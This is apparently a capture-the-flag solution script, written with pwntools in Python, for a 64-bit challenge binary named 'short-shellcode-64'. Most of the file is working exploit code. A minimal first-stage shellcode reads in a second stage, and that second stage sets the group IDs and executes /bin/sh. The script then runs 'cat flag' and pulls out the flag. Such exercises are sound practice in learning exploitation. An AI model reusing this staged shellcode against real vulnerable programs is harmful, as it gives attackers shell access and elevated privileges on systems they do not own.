from pwn import *
import re

context.arch = 'amd64'

# Just like in the 32 bit version, I used read to get more bytes of assembly
# into memory and jump to it

stage1 = asm('''
    .att_syntax
    push %rcx      
    pop %rsi      
    xor %eax, %eax /* setup for read, using 32 bit registers for less bytes */ 
    xor %edi, %edi
    push $0x7f     
    pop %rdx    
    syscall   
''')

with open('shellcode.bin', 'wb') as f:
    f.write(stage1)

io = process('./short-shellcode-64')

# Standard 64 bit shellcode from previous challenges

stage2 = asm('''
    .att_syntax
    push $108
    pop %rax
    syscall
    
    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall
    
    xor %rdx, %rdx
    movabs $0x68732f6e69622f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
''')


time.sleep(0.5)
io.send(stage2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
